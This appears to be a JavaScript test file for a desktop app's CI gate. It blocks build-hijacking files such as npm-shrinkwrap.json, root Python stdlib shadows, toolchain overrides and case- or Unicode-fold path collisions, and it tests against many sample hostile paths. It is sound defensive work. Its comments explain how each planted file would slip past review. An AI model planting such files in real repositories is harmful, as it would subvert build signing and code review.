// Round-20 مهم 1/2 + بسيط: npm-shrinkwrap.json is the
// lockfile npm reads BEFORE package-lock.json, so a
// planted one replaced the whole reviewed signer graph
// (evil bin: tauri beside the signing key) while every
// lockfile gate stayed green; a root *.py shadows the
// Python stdlib for the sign job's stdin script
// (json.py/datetime.py kin — python3 -I in build.yml is
// the primary fix, this ban is the second defense; a
// .py in a subdirectory is not on that sys.path and
// stays allowed); and clippy.toml/rustfmt.toml at the
// root are found by both tools' upward search from
// src-tauri, so disable_all_formatting / raised clippy
// thresholds there would hollow out the fmt/clippy
// gates (the dotted and src-tauri spellings already
// fell to the hidden-segment and round-11 inventories).
// Round-21 بسيط + توصية: the root-.py second defense
// missed the package (json/__init__.py, which even
// beats json.py) and sourceless bytecode (json.pyc /
// .pyo) shadows — python3 -I stays the primary fix;
// and tsconfig/jsconfig/renovate have no legitimate
// use in this repo (no TypeScript, Dependabot is the
// chosen updater), so their config surface is closed
// outright instead of left as a conditional surface.
// Round-22 بسيط CI-1: the same second defense missed
// the native-extension shadows (json.so, json.abi3.so,
// json.cpython-*.so, json.pyd — each loads and runs
// at a plain import json) and the package bytecode /
// native forms (json/__init__.pyc/.pyo/.so/.abi3.so).
// python3 -I is still the primary fix; this closes
// the second defense to its stated purpose. A .py/.pyc
// in a subdirectory (tools/helper.py) is not on that
// sys.path and stays allowed, as before.
const TOOLING_RULES = [
  [/(^|\/)\.cargo(\/|$)/i,
    '.cargo config can set rustc-wrapper/build target'],
  [/(^|\/)rust-toolchain(\.toml)?$/i,
    'rust-toolchain overrides the pinned 1.100.1'],
  [/(^|\/)\.npmrc$/i, '.npmrc can set script-shell/registry'],
  [/(^|\/)\.yarnrc(\.yml)?$/i, 'yarn config steers installs'],
  [/(^|\/)\.pnpmrc$/i, 'pnpm config steers installs'],
  [/(^|\/)pnpm-workspace\.yaml$/i,
    'pnpm workspace steers installs'],
  [/(^|\/)(yarn\.lock|pnpm-lock\.yaml|bun\.lockb?)$/i,
    'a second package-manager lockfile is unreviewed'],
  [/(^|\/)npm-shrinkwrap\.json$/i,
    'npm-shrinkwrap.json is read by npm before ' +
    'package-lock.json and would replace the reviewed ' +
    'signer graph (round-20 مهم 1)'],
  [/^[^/]+\.py$/i,
    'a root .py file shadows the Python stdlib in the ' +
    'sign job (json.py/datetime.py kin; round-20 مهم 2)'],
  [/^[^/]+\.py[co]$/i,
    'a root .pyc/.pyo shadows the Python stdlib in ' +
    'the sign job exactly like a root .py ' +
    '(sourceless bytecode; round-21 بسيط)'],
  [/^[^/]+\/__init__\.py$/i,
    'a root package (json/__init__.py kin) shadows ' +
    'the Python stdlib in the sign job and even ' +
    'beats a root .py (round-21 بسيط)'],
  [/^[^/]+\.(so|pyd)$/i,
    'a root native extension (json.so / json.abi3.so / ' +
    'json.cpython-*.so / json.pyd kin) shadows the ' +
    'Python stdlib in the sign job exactly like a root ' +
    '.py (round-22 بسيط CI-1)'],
  [/^[^/]+\/__init__(\.[^/]+)?\.(py[co]|so|pyd)$/i,
    'a root package bytecode/native init ' +
    '(json/__init__.pyc / .pyo / .so / .abi3.so kin) ' +
    'shadows the Python stdlib in the sign job exactly ' +
    'like json/__init__.py (round-22 بسيط CI-1)'],
  [/(^|\/)(tsconfig|jsconfig)(\.[^/]+)?\.jsonc?$/i,
    'tsconfig/jsconfig has no legitimate use in this ' +
    'repo (no TypeScript) and can steer editor/CodeQL ' +
    'extraction unreviewed (round-21 توصية)'],
  [/^renovate\.jsonc?$/i,
    'renovate config has no legitimate use in this ' +
    'repo (Dependabot is the chosen updater) and can ' +
    'steer dependency updates unreviewed (round-21)'],
  [/(^|\/)\.?clippy\.toml$/i,
    'clippy.toml is found by upward search from ' +
    'src-tauri and narrows the clippy gate (round-20)'],
  [/(^|\/)\.?rustfmt\.toml$/i,
    'rustfmt.toml is found by upward search from the ' +
    'formatted files and can disable formatting ' +
    '(round-20)'],
  [/(^|\/)(\.node-version|\.nvmrc|\.tool-versions|mise\.toml|\.mise\.toml)$/i,
    'version-manager pin overrides the Node/Rust pins'],
  [/(^|\/)\.envrc$/i, 'direnv file executes on cd'],
  [/(^|\/)(deno\.jsonc?|bunfig\.toml|\.bunfig\.toml)$/i,
    'alternate runtime config is unreviewed'],
  [/\.json5$/i, 'JSON5 config (CI 6: tauri.conf.json5 kin)'],
  [/(^|\/)[^/]*entitlements[^/]*$/i,
    'entitlements file merges into the macOS bundle (CI 6)']
];

function toolingProblems(files) {
  const problems = [];
  // Round-22 بسيط CI-2: case-only path collisions.
  // The gate runs on ubuntu (case-sensitive), but the
  // Windows/macOS runners' filesystems are not: two
  // tracked paths differing only in letter case
  // (readme.md beside README.md, SRC/APP.JS beside
  // src/app.js) collide at checkout there and only one
  // survives in the working tree — the one sorting
  // last in the index — so the signed build can read
  // a different file than every ubuntu gate read. A
  // duplicate lower-cased path is therefore forbidden
  // surface here; trackedProblems (round14) applies
  // the same check to the git index, the CI reference.
  // Round-23 بسيط 7: folding only the full path missed
  // a collision at directory level — SRC-TAURI/tests/
  // evil.rs, SRC/evil.js, TESTS/evil.test.js and
  // src-tauri/src/BIN/evil.rs each merge into the
  // reviewed directory at checkout on Windows/macOS,
  // and a file named SRC collides with the src/
  // directory itself, while every full path stayed
  // distinct. Every path prefix (each ancestor plus
  // the full path) is therefore registered folded,
  // and the fold key is NFC-normalized as well, so a
  // café NFC/NFD pair (the round-23 recommended
  // rider) collides here too instead of only on a
  // normalizing filesystem. A shared ancestor spelled
  // identically is the same directory and stays
  // clean; the same spelling as both file and
  // ancestor, or a repeated full path, collides.
  // Prefix registration alone cannot catch the
  // singleton spellings the audit named —
  // src-tauri/src/BIN/evil.rs and
  // src-tauri/TESTS/evil.rs have no bin/tests ancestor
  // in the real tree to collide with, yet cargo's
  // case-insensitive lookup on Windows/macOS discovers
  // BIN/TESTS as src/bin and tests/ and executes code
  // no ubuntu gate compiled. A segment that folds to
  // a reserved tooling directory name (cargo
  // auto-discovery tests/benches/examples/bin, the
  // frontend/backend roots src/src-tauri, and
  // .github/workflows) must therefore carry the exact
  // canonical spelling, mirroring trackedProblems
  // (round14); the exact spellings stay green here.
  // Round-24 بسيط 6: toLowerCase alone is not the
  // NTFS/APFS fold. Long s (U+017F) folds to s and
  // dotless i (U+0131) to i there, final sigma
  // (U+03C2) to sigma, and the micro sign (U+00B5)
  // to mu (U+03BC), while toLowerCase keeps all four
  // distinct — so a long-s spelling of src/src-tauri/
  // capabilities merged into the reviewed directory
  // at checkout (or was discovered as it) while this
  // gate stayed green, exactly the round-23 scenario
  // in another spelling, and a sigma/final-sigma or
  // micro/mu pair collided only on the runner. The
  // fold key therefore maps those four letters after
  // lower-casing, and the same folded spelling is
  // what the reserved-segment check, the prefix
  // collision key, and every reserved file name
  // below (npm-shrinkwrap.json, rust-toolchain.toml,
  // tsconfig.json and kin, via TOOLING_RULES and the
  // basename checks) are judged on — a variant
  // spelling of a forbidden name is that name. The
  // reserved segments also name the ACL and
  // build-output directories (capabilities/
  // permissions, node_modules, dist, release-assets):
  // their exact spellings are the reviewed/skipped
  // ones and stay green, a fold variant of any of
  // them is unreviewed surface merging into it.
  // Round-25 بسيط 5: the four letters above were
  // not the whole simple-case-folding set. A full
  // sweep for letters whose uppercase lowers to a
  // different letter found 23: those four and 19
  // more (U+0345, U+03D0, U+03D1, U+03D5, U+03D6,
  // U+03F0, U+03F1, U+03F5, U+1C80–U+1C88, U+1E9B,
  // U+1FBE) — ϰ/κ, ϱ/ρ, ϵ/ε, ϑ/θ, ϕ/φ, ϖ/π, ϐ/β,
  // the Cyrillic U+1C80 kin, ẛ/ṡ and ͅ/ι/ι pairs
  // merged on NTFS/APFS exactly like σ/ς while
  // toLowerCase kept them distinct. The fold map
  // now carries the whole swept set, so the class
  // is closed, not sampled; a single non-ASCII name
  // colliding with nothing stays clean.
  // Round-26 بسيط 1 (CI): APFS folds with FULL case
  // folding, not the simple fold above: ß/ẞ fold to
  // ss and the FB00–FB06 ligatures to ff/fi/fl/ffi/
  // ffl/st/st — the whole set whose full fold differs
  // from its lowercase and lands in ASCII. toLowerCase
  // kept straße/strasse and ﬁle/file distinct, so a
  // permißions/ or ruﬆ-toolchain.toml singleton
  // merged into the reviewed permissions/ / the
  // toolchain file rustup opens by literal path on
  // the macOS runner while this gate stayed green.
  // The map therefore carries the full-fold letters
  // too (ẞ lower-cases to ß first; both are listed so
  // the set reads whole), and assets joins the
  // reserved segments so aßets/ is the variant of the
  // reviewed assets/ it folds to.
  // Round-27 بسيط 5: that closed only the ASCII-
  // landing part of full folding. APFS folds the
  // whole of it, and a sweep of every Unicode code
  // point (casefold against NFC→lower→map→NFC, a
  // gap being a letter whose gate key differs from
  // its casefold's gate key) found 71 more: ŉ
  // (U+0149), և (U+0587), ẚ (U+1E9A), the Greek
  // ypogegrammeni letters U+1F80–1F8F/1F90–1F9F/
  // 1FA0–1FAF and kin, and the Armenian ligatures
  // U+FB13–FB17 — ᾀ/ἀι, ᾳ/αι, ﬓ/մն pairs merged
  // on the macOS runner while both path gates
  // stayed green. The 44 lowercase entries below
  // (values are each letter's casefold; the capital
  // forms lower-case onto them first) leave zero
  // gaps in the same sweep, so the full-fold class
  // is closed whole, not sampled; a singleton
  // colliding with nothing stays clean.
  const FOLD_MAP = {
    '\u017f': 's', '\u0131': 'i',
    '\u03c2': '\u03c3', '\u00b5': '\u03bc',
    '\u0345': '\u03b9', '\u1fbe': '\u03b9',
    '\u03d0': '\u03b2', '\u03d1': '\u03b8',
    '\u03d5': '\u03c6', '\u03d6': '\u03c0',
    '\u03f0': '\u03ba', '\u03f1': '\u03c1',
    '\u03f5': '\u03b5',
    '\u1c80': '\u0432', '\u1c81': '\u0434',
    '\u1c82': '\u043e', '\u1c83': '\u0441',
    '\u1c84': '\u0442', '\u1c85': '\u0442',
    '\u1c86': '\u044a', '\u1c87': '\u0463',
    '\u1c88': '\ua64b', '\u1e9b': '\u1e61',
    '\u00df': 'ss', '\u1e9e': 'ss',
    '\ufb00': 'ff', '\ufb01': 'fi', '\ufb02': 'fl',
    '\ufb03': 'ffi', '\ufb04': 'ffl',
    '\ufb05': 'st', '\ufb06': 'st',
    // Full folding beyond ASCII (round-27 بسيط 5):
    // ŉ/և/ẚ, the Greek ypogegrammeni set, and the
    // Armenian ligatures FB13–FB17.
    '\u0149': '\u02bcn', '\u0587': '\u0565\u0582',
    '\u1e9a': 'a\u02be',
    '\u1f80': '\u1f00\u03b9', '\u1f81': '\u1f01\u03b9',
    '\u1f82': '\u1f02\u03b9', '\u1f83': '\u1f03\u03b9',
    '\u1f84': '\u1f04\u03b9', '\u1f85': '\u1f05\u03b9',
    '\u1f86': '\u1f06\u03b9', '\u1f87': '\u1f07\u03b9',
    '\u1f90': '\u1f20\u03b9', '\u1f91': '\u1f21\u03b9',
    '\u1f92': '\u1f22\u03b9', '\u1f93': '\u1f23\u03b9',
    '\u1f94': '\u1f24\u03b9', '\u1f95': '\u1f25\u03b9',
    '\u1f96': '\u1f26\u03b9', '\u1f97': '\u1f27\u03b9',
    '\u1fa0': '\u1f60\u03b9', '\u1fa1': '\u1f61\u03b9',
    '\u1fa2': '\u1f62\u03b9', '\u1fa3': '\u1f63\u03b9',
    '\u1fa4': '\u1f64\u03b9', '\u1fa5': '\u1f65\u03b9',
    '\u1fa6': '\u1f66\u03b9', '\u1fa7': '\u1f67\u03b9',
    '\u1fb2': '\u1f70\u03b9', '\u1fb3': '\u03b1\u03b9',
    '\u1fb4': '\u03ac\u03b9',
    '\u1fb7': '\u03b1\u0342\u03b9',
    '\u1fc2': '\u1f74\u03b9', '\u1fc3': '\u03b7\u03b9',
    '\u1fc4': '\u03ae\u03b9',
    '\u1fc7': '\u03b7\u0342\u03b9',
    '\u1ff2': '\u1f7c\u03b9', '\u1ff3': '\u03c9\u03b9',
    '\u1ff4': '\u03ce\u03b9',
    '\u1ff7': '\u03c9\u0342\u03b9',
    '\ufb13': '\u0574\u0576', '\ufb14': '\u0574\u0565',
    '\ufb15': '\u0574\u056b', '\ufb16': '\u057e\u0576',
    '\ufb17': '\u0574\u056d'
  };
  const foldPath = (s) => s.normalize('NFC')
    .toLowerCase()
    .replace(/[\u017f\u0131\u03c2\u00b5\u0345\u1fbe\u03d0\u03d1\u03d5\u03d6\u03f0\u03f1\u03f5\u1c80-\u1c88\u1e9b\u00df\u1e9e\ufb00-\ufb06\u0149\u0587\u1e9a\u1f80-\u1f87\u1f90-\u1f97\u1fa0-\u1fa7\u1fb2-\u1fb4\u1fb7\u1fc2-\u1fc4\u1fc7\u1ff2-\u1ff4\u1ff7\ufb13-\ufb17]/g,
      (c) => FOLD_MAP[c])
    .normalize('NFC');
  const RESERVED_SEGMENTS = new Set([
    'src', 'src-tauri', 'tests', 'benches', 'examples',
    'bin', '.github', 'workflows', 'capabilities',
    'permissions', 'node_modules', 'dist',
    'release-assets', 'assets'
  ]);
  const seenPrefixes = new Map(); // folded -> Map exact -> kinds
  for (const file of files) {
    const bare = file.endsWith(' [symlink]')
      ? file.slice(0, -' [symlink]'.length) : file;
    const foldedFile = foldPath(bare);
    const segments = bare.split('/');
    for (const segment of segments) {
      const foldedSegment = foldPath(segment);
      // Round-25 مشتبه Win32 (cheap hardening rider):
      // a segment Win32 cannot represent as spelled —
      // trailing dot/space (stripped there, so
      // package.json. IS package.json), a reserved
      // device stem (con/prn/aux/nul/com1-9/lpt1-9,
      // superscript ¹²³ spellings included, with any
      // extension), or a character Win32 forbids
      // (< > : " | ? * \ and controls, the ADS colon
      // included). git's core.protectNTFS already
      // refuses these at checkout loudly, so this is
      // hardening, not a silent-execution fix; the
      // reviewed tree carries none of them.
      // Round-26 riders on the same gate: the DOS
      // device names conin$/conout$/clock$ (the system
      // library treats them as devices with any
      // extension, exactly like con) join the reserved
      // stems — com0/lpt0 are not reserved and stay
      // clean — and an 8.3 short-name segment
      // (SRC-TA~1, PACKAG~1.JSO: ~<digits> before a dot
      // or the segment end) is refused, since on a
      // volume with 8.3 creation enabled that spelling
      // can name the reviewed src-tauri/package.json
      // itself; no legitimate name in the tree carries
      // the pattern, and a ~ not followed by digits
      // before a dot/end stays an ordinary name.
      const stem = foldedSegment.split('.')[0]
        .replace(/[. ]+$/, '');
      if (/[. ]$/.test(segment) ||
          /^(?:con|prn|aux|nul|conin\$|conout\$|clock\$|(?:com|lpt)[1-9\u00b9\u00b2\u00b3])$/
            .test(stem) ||
          /~\d+(?:\.|$)/
            .test(segment) ||
          /[<>:\"|?*\\\u0000-\u001f\u007f-\u009f]/
            .test(segment)) {
        problems.push(file + ': path segment ' +
          JSON.stringify(segment) + ' is not a valid ' +
          'Win32 segment (trailing dot/space, reserved ' +
          'device name, 8.3 short name, or forbidden ' +
          'character) — it ' +
          'names a different file, or no file, on the ' +
          'Windows runner (round-25 Win32 rider, ' +
          'round-26 8.3/CONIN$ riders)');
      }
      if (RESERVED_SEGMENTS.has(foldedSegment) &&
          segment !== foldedSegment) {
        problems.push(file + ': path segment ' +
          segment + ' is a case/normalization ' +
          'variant of the reserved tooling directory ' +
          foldedSegment + ' — on the case-insensitive ' +
          'Windows/macOS runners cargo/tooling discovers ' +
          'it as ' + foldedSegment + '/, so code no ' +
          'ubuntu gate read would execute ' +
          '(round-23 بسيط 7)');
      }
    }
    let reportedCollision = false;
    for (let depth = 1; depth <= segments.length; depth++) {
      const prefix = segments.slice(0, depth).join('/');
      const isFull = depth === segments.length;
      const folded = foldPath(prefix);
      let variants = seenPrefixes.get(folded);
      if (!variants) {
        variants = new Map();
        seenPrefixes.set(folded, variants);
      }
      const kinds = variants.get(prefix) || new Set();
      const collides =
        [...variants.keys()].some((seen) => seen !== prefix) ||
        (isFull && kinds.has('file')) ||
        (isFull && kinds.has('ancestor')) ||
        (!isFull && kinds.has('file'));
      if (collides && !reportedCollision &&
          (!kinds.has(isFull ? 'file' : 'ancestor') ||
           (isFull && kinds.has('file')))) {
        reportedCollision = true;
        problems.push(file + ': path prefix ' + prefix +
          ' collides with an existing path when letter ' +
          'case and Unicode normalization are folded — ' +
          'on the case-insensitive Windows/macOS ' +
          'runners it merges into the reviewed ' +
          'directory (or replaces it) at checkout, so ' +
          'the signed build would read a file no ubuntu ' +
          'gate read (round-22 بسيط CI-2, round-23 ' +
          'بسيط 7)');
      }
      kinds.add(isFull ? 'file' : 'ancestor');
      variants.set(prefix, kinds);
    }
    // Round-14 متوسط CI 7: no symlinks in the tree
    // (walker marks them via lstat). A linked
    // permissions/capabilities/config redirects a
    // reviewed path into unreviewed content.
    if (file.endsWith(' [symlink]')) {
      problems.push(file + ': symlink in the tree is ' +
        'unreviewed surface — reviewed paths must be ' +
        'real files/directories');
    }
    for (const [re, why] of TOOLING_RULES) {
      // Round-24 بسيط 6: judged on the folded spelling
      // too, so npm-ſhrinkwrap.json / ruſt-toolchain
      // .toml / tſconfig.json are the forbidden names
      // they fold to on the runners, not new names.
      if (re.test(file) || re.test(foldedFile)) {
        problems.push(file + ' is forbidden tool-directing ' +
          'surface: ' + why + ' — review it in this gate first');
      }
    }
    const base = file.split('/').pop();
    const lowerBase = foldPath(base);
    if (lowerBase === 'package.json' && file !== 'package.json') {
      problems.push(file + ': nested package.json steers ' +
        'module resolution; only the root one is reviewed');
    }
    if (lowerBase === 'package-lock.json' &&
        file !== 'package-lock.json') {
      problems.push(file + ': nested lockfile is unreviewed');
    }
    if (lowerBase === 'cargo.toml' &&
        file !== 'src-tauri/Cargo.toml') {
      problems.push(file + ': Cargo.toml outside src-tauri ' +
        'can redirect the workspace/build');
    }
    if (lowerBase === 'cargo.lock' &&
        file !== 'src-tauri/Cargo.lock') {
      problems.push(file + ': Cargo.lock outside src-tauri ' +
        'is unreviewed');
    }
    if (lowerBase === 'codeowners' && file !== 'CODEOWNERS') {
      problems.push(file + ': CODEOWNERS is reviewed only ' +
        'at the repo root');
    }
    if (/^funding\.ya?ml$/i.test(lowerBase) &&
        file !== '.github/FUNDING.yml') {
      problems.push(file + ': FUNDING is reviewed only at ' +
        '.github/FUNDING.yml');
    }
    // Round-13 (مشتبه آمن): a Tauri config outside
    // src-tauri was in no inventory (round 11 walks
    // src-tauri only). Which config the CLI resolves
    // first is unverified, so any tauri*.conf.json/toml
    // or Tauri.toml anywhere else — root, src/, docs/,
    // any case — is unreviewed until read here.
    if (/^tauri(\.[^/]+)?\.(conf\.)?(json|toml)$/i.test(lowerBase) &&
        file !== 'src-tauri/tauri.conf.json') {
      problems.push(file + ': Tauri config outside ' +
        'src-tauri/tauri.conf.json is unreviewed — the ' +
        'CLI config search order must not find a second ' +
        'config no gate reads');
    }
    if (/\.plist$/i.test(foldedFile) &&
        file !== 'src-tauri/Info.plist') {
      problems.push(file + ': plist keys merge into the ' +
        'bundle and win (CI 6); only src-tauri/Info.plist ' +
        'is reviewed');
    }
    // Hidden surface: only .gitignore and .github/ are
    // reviewed. This catches .cargo/.npmrc/.vscode kin even
    // under names the rules above do not enumerate.
    for (const segment of file.split('/')) {
      if (segment.startsWith('.') && segment !== '.gitignore' &&
          segment !== '.github') {
        problems.push(file + ': hidden path segment ' +
          JSON.stringify(segment) + ' is unreviewed ' +
          'tool-directing surface');
        break;
      }
    }
  }
  return problems;
}

test('no tool-directing files outside the reviewed set (مهم 1)', () => {
  assert.deepEqual(toolingProblems(treeFiles()), [],
    'tool-directing surface drifted from the reviewed set');
  // The workflows directory itself: a third workflow is a
  // new CI surface no gate reads.
  assert.deepEqual(
    exactListProblems('.github/workflows entries',
      fs.readdirSync(path.join(root, '.github/workflows')),
      ['build.yml', 'codeql.yml']),
    [], 'workflow inventory drifted');
});

test('tooling gate catches root/nested steering files (synthetic)', () => {
  const clean = [
    'package.json', 'package-lock.json', '.gitignore',
    '.github/FUNDING.yml', '.github/workflows/build.yml',
    'CODEOWNERS', 'src-tauri/Cargo.toml', 'src-tauri/Cargo.lock',
    'src-tauri/Info.plist', 'src-tauri/tauri.conf.json',
    'src/app.js', 'tests/round12-ci.test.js', 'README.md',
    // Round-20 مهم 2: only a ROOT .py shadows the sign
    // job's stdlib; a .py in a subdirectory is not on
    // that sys.path and stays allowed.
    'tools/helper.py',
    // Round-21: the bytecode ban is root-only the same
    // way, and names merely mentioning the banned
    // configs are not the configs.
    'tools/helper.pyc',
    // Round-22 بسيط CI-1: the native-extension ban is
    // root/package-init only the same way.
    'tools/helper.so',
    'docs/tsconfig-notes.md',
    'renovate-notes.md'
  ];
  assert.deepEqual(toolingProblems(clean), [],
    'unmutated inventory must pass');
  for (const extra of [
    '.cargo/config.toml',
    '.cargo/config',
    'src-tauri/.cargo/config',
    'src-tauri/.cargo/config.toml',
    'rust-toolchain.toml',
    'src-tauri/rust-toolchain.toml',
    'rust-toolchain',
    '.npmrc',
    'src/.npmrc',
    '.yarnrc.yml',
    'yarn.lock',
    'pnpm-lock.yaml',
    '.nvmrc',
    '.node-version',
    '.envrc',
    'src/package.json',
    'tests/package.json',
    'Cargo.toml',
    'Cargo.lock',
    'src-tauri/tauri.conf.json5',
    'src-tauri/tauri.windows.conf.json5',
    'src-tauri/entitlements.plist',
    'src-tauri/extra.plist',
    'docs/CODEOWNERS',
    '.github/CODEOWNERS',
    'FUNDING.yml',
    '.github/FUNDING.yaml',
    '.vscode/settings.json',
    '.editorconfig',
    // Round-13 case variants (مشتبه آمن): invisible to a
    // case-sensitive inventory, live on Windows/macOS
    // runners.
    'Rust-Toolchain.toml',
    'src-tauri/RUST-TOOLCHAIN',
    'CARGO.TOML',
    'src-tauri/CARGO.TOML',
    'src/Package.json',
    'Package.json',
    'PACKAGE-LOCK.JSON',
    'src-tauri/Cargo.Lock',
    '.NPMRC',
    'Yarn.lock',
    'codeowners',
    '.github/funding.yml',
    // Round-13 Tauri config outside src-tauri.
    'tauri.conf.json',
    'Tauri.toml',
    'src/Tauri.toml',
    'docs/tauri.conf.json',
    'src-tauri/Tauri.toml',
    'TAURI.CONF.JSON',
    'src-tauri/tauri.windows.conf.json',
    // Round-14 متوسط CI 7: symlinks anywhere.
    'src-tauri/permissions [symlink]',
    'src-tauri/capabilities [symlink]',
    'src/app.js [symlink]',
    'dist [symlink]',
    'src-tauri/target [symlink]',
    // Round-20 مهم 1: the lockfile npm reads first, at
    // the root and in a case variant live on Windows.
    'npm-shrinkwrap.json',
    'NPM-SHRINKWRAP.JSON',
    // Round-20 مهم 2: stdlib shadows in the root, every
    // module the sign script imports and kin, any case.
    'json.py',
    'datetime.py',
    'glob.py',
    'os.py',
    'sys.py',
    'sitecustomize.py',
    'JSON.PY',
    // Round-20 بسيط: root clippy/rustfmt configs, any
    // case (live on case-insensitive runners).
    'clippy.toml',
    'CLIPPY.TOML',
    'rustfmt.toml',
    'Rustfmt.toml',
    'RUSTFMT.TOML',
    // Round-21 بسيط: package and bytecode stdlib
    // shadows, any case (live on case-insensitive
    // runners).
    'json.pyc',
    'JSON.PYC',
    'json.pyo',
    'datetime.pyo',
    'json/__init__.py',
    'tools/__init__.py',
    'datetime/__init__.py',
    'encodings/__init__.py',
    'JSON/__INIT__.PY',
    // Round-21 توصية: tsconfig/jsconfig at the root,
    // nested, suffixed, .jsonc and case variants;
    // renovate at the root in both documented forms.
    'tsconfig.json',
    'tsconfig.base.json',
    'tsconfig.jsonc',
    'TSCONFIG.JSON',
    'src/tsconfig.json',
    'docs/tsconfig.build.jsonc',
    'jsconfig.json',
    'src/jsconfig.json',
    'JSCONFIG.JSONC',
    'renovate.json',
    'renovate.jsonc',
    'RENOVATE.JSON',
    // Round-22 بسيط CI-1: native-extension and package
    // bytecode/native stdlib shadows, any case.
    'json.so',
    'json.abi3.so',
    'json.cpython-312-x86_64-linux-gnu.so',
    'json.pyd',
    'JSON.SO',
    'json/__init__.pyc',
    'json/__init__.pyo',
    'json/__init__.so',
    'json/__init__.abi3.so',
    'json/__init__.cpython-312-x86_64-linux-gnu.so',
    'JSON/__INIT__.PYC',
    // Round-22 بسيط CI-2: case-only collisions with
    // the clean set's README.md / src/app.js — each
    // pair collapses to one file on Windows/macOS.
    'readme.md',
    'Readme.md',
    'SRC/APP.JS',
    'src/App.js',
    'Src/app.js',
    // Round-23 بسيط 7: directory-level collisions —
    // the full path is new, but a prefix merges into
    // a reviewed directory at checkout on
    // Windows/macOS, and a bare SRC/TESTS file
    // collides with the directory itself.
    'SRC-TAURI/tests/evil.rs',
    'SRC-TAURI/src/bin/evil.rs',
    'SRC/evil.js',
    'TESTS/evil.test.js',
    'SRC',
    'TESTS',
    'src',
    // Singleton reserved spellings: no bin/tests/
    // benches/examples ancestor exists in the clean
    // set (or the real tree) to collide with, yet
    // cargo discovers them on Windows/macOS.
    'src-tauri/src/BIN/evil.rs',
    'src-tauri/TESTS/evil.rs',
    'src-tauri/BENCHES/evil.rs',
    'src-tauri/EXAMPLES/evil.rs',
    '.github/WORKFLOWS/evil.yml',
    // Round-24 بسيط 6: fold variants toLowerCase
    // keeps distinct (long s, dotless i) merge into
    // the reserved directory / forbidden file name on
    // NTFS/APFS exactly like the case variants above.
    '\u017frc/evil.js',
    '\u017frc/app.js',
    'te\u017fts/evil.test.js',
    '\u017frc-tauri/tests/evil.rs',
    '\u017frc-tauri/capabilities/evil.json',
    'src-tauri/capabilitie\u017f/evil.json',
    'src-tauri/permission\u017f/evil.toml',
    'src-tauri/src/b\u0131n/evil.rs',
    'node_module\u017f/evil.js',
    'di\u017ft/evil.js',
    'release-a\u017f\u017fets/evil.exe',
    'npm-\u017fhrinkwrap.json',
    'ru\u017ft-toolchain.toml',
    'src-tauri/ru\u017ft-toolchain.toml',
    't\u017fconfig.json',
    'src/t\u017fconfig.json',
    // Round-25 Win32 rider: trailing dot/space
    // segments (file and directory), reserved device
    // stems with/without extension and in the
    // superscript spellings, and forbidden
    // characters (ADS colon and backslash included).
    'package.json.',
    'package.json ',
    'npm-shrinkwrap.json.',
    'src./evil.js',
    'src /evil.js',
    'docs/name.md.',
    'docs/name.md ',
    'con',
    'docs/CON.txt',
    'src/con.js',
    'docs/prn.md',
    'aux',
    'nul.txt',
    'docs/com1',
    'COM9.txt',
    'docs/lpt1.md',
    'LPT9',
    'docs/COM\u00b9.txt',
    'com\u00b2',
    'docs/lpt\u00b3.md',
    'docs/a<b.md',
    'docs/a>b.md',
    'src/app.js:evil',
    'docs/a"b.md',
    'docs/a|b.md',
    'docs/a?b.md',
    'docs/a*b.md',
    'src\\evil.js',
    'docs/a\u0001b.md',
    'docs/a\u007fb.md',
    'docs/a\u0085b.md',
    // Round-26 بسيط 1 (CI): full-fold singletons that
    // merge into a reviewed name on APFS with no
    // collision to fail loudly — permissions/,
    // rust-toolchain.toml, release-assets/, assets/,
    // Info.plist, workflows/.
    'src-tauri/permi\u00dfions/evil.json',
    'src-tauri/permi\u1e9eions/evil.json',
    'ru\ufb06-toolchain.toml',
    'release-a\u00dfets/evil.exe',
    'src-tauri/Info.pli\ufb06',
    'a\u00dfets/evil.png',
    '.github/work\ufb02ows/evil.yml',
    // Round-26 riders: 8.3 short-name segments and
    // the conin$/conout$/clock$ device names, with
    // and without extension, nested and at the root.
    'SRC-TA~1/capabilities/evil.json',
    'src-tauri/CAPABI~1/evil.json',
    'PACKAG~1.JSO',
    'src-ta~1/evil.js',
    'src-tauri/TAURIC~1.JSO',
    'CONIN$',
    'CONOUT$.txt',
    'src/CONIN$',
    'CLOCK$',
    'conin$.txt',
    'clock$.txt'
  ]) {
    assert.ok(toolingProblems([...clean, extra]).length > 0,
      'steering file must fail: ' + extra);
  }
  // Round-23 بسيط 7, paired forms the clean set has
  // no ancestor for: a BIN/ directory beside bin/,
  // and a café NFC/NFD pair (fold key normalized).
  for (const pair of [
    ['src-tauri/src/bin/meeqat.rs',
      'src-tauri/src/BIN/evil.rs'],
    ['src-tauri/tests/ok.rs', 'src-tauri/TESTS/evil.rs'],
    ['docs/caf\u00e9.md', 'docs/cafe\u0301.md'],
    ['docs/Caf\u00e9.md', 'docs/cafe\u0301.md'],
    // Round-24 بسيط 6, paired fold collisions with no
    // reserved name involved: sigma/final-sigma and
    // micro-sign/mu merge on the runners, and so do
    // long-s/s and dotless-i/i spellings of one name.
    ['\u03c3/evil.js', '\u03c2/evil.js'],
    ['docs/\u00b5.md', 'docs/\u03bc.md'],
    ['docs/\u017fecret.md', 'docs/secret.md'],
    ['docs/b\u0131n.md', 'docs/bin.md'],
    // Round-25 بسيط 5: the remaining 19 simple-fold
    // letters, each paired with the letter it folds
    // to, as a directory and as a file — the whole
    // swept set, so no pair merges only on the
    // Windows/macOS runners.
    ...[
      ['\u0345', '\u03b9'], ['\u1fbe', '\u03b9'],
      ['\u03d0', '\u03b2'], ['\u03d1', '\u03b8'],
      ['\u03d5', '\u03c6'], ['\u03d6', '\u03c0'],
      ['\u03f0', '\u03ba'], ['\u03f1', '\u03c1'],
      ['\u03f5', '\u03b5'],
      ['\u1c80', '\u0432'], ['\u1c81', '\u0434'],
      ['\u1c82', '\u043e'], ['\u1c83', '\u0441'],
      ['\u1c84', '\u0442'], ['\u1c85', '\u0442'],
      ['\u1c86', '\u044a'], ['\u1c87', '\u0463'],
      ['\u1c88', '\ua64b'], ['\u1e9b', '\u1e61']
    ].flatMap(([variant, folded]) => [
      [variant + '/evil.js', folded + '/evil.js'],
      ['docs/' + variant + '.md',
        'docs/' + folded + '.md']
    ]),
    // Round-26 بسيط 1 (CI): full-fold collision
    // pairs — ß/ẞ against ss and every FB00–FB06
    // ligature against its ASCII expansion merge on
    // APFS exactly like the simple-fold pairs above.
    ['docs/stra\u00dfe.txt', 'docs/strasse.txt'],
    ['docs/\ufb00.txt', 'docs/ff.txt'],
    ['docs/\ufb01le.txt', 'docs/file.txt'],
    ['docs/\ufb02.txt', 'docs/fl.txt'],
